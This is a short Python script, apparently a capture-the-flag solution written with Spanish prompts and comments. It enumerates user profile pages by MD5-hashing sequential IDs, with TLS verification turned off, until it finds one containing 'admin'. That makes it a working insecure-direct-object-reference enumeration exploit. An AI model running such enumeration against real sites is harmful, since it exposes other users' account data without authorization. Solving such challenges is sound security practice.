import hashlib
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

URL = input("Ingresar URL de la instancia del reto: ").strip()

for id in range(3000, 3100):
    hash = hashlib.md5(str(id).encode()).hexdigest()
    respuesta = requests.get(f"{URL}profile/user/{hash}", timeout=3, verify=False)
    # Filtra las respuestas para que solo se imprima la que contenga el texto "admin"
    if "admin" in respuesta.text:
        print(respuesta.text)
        break
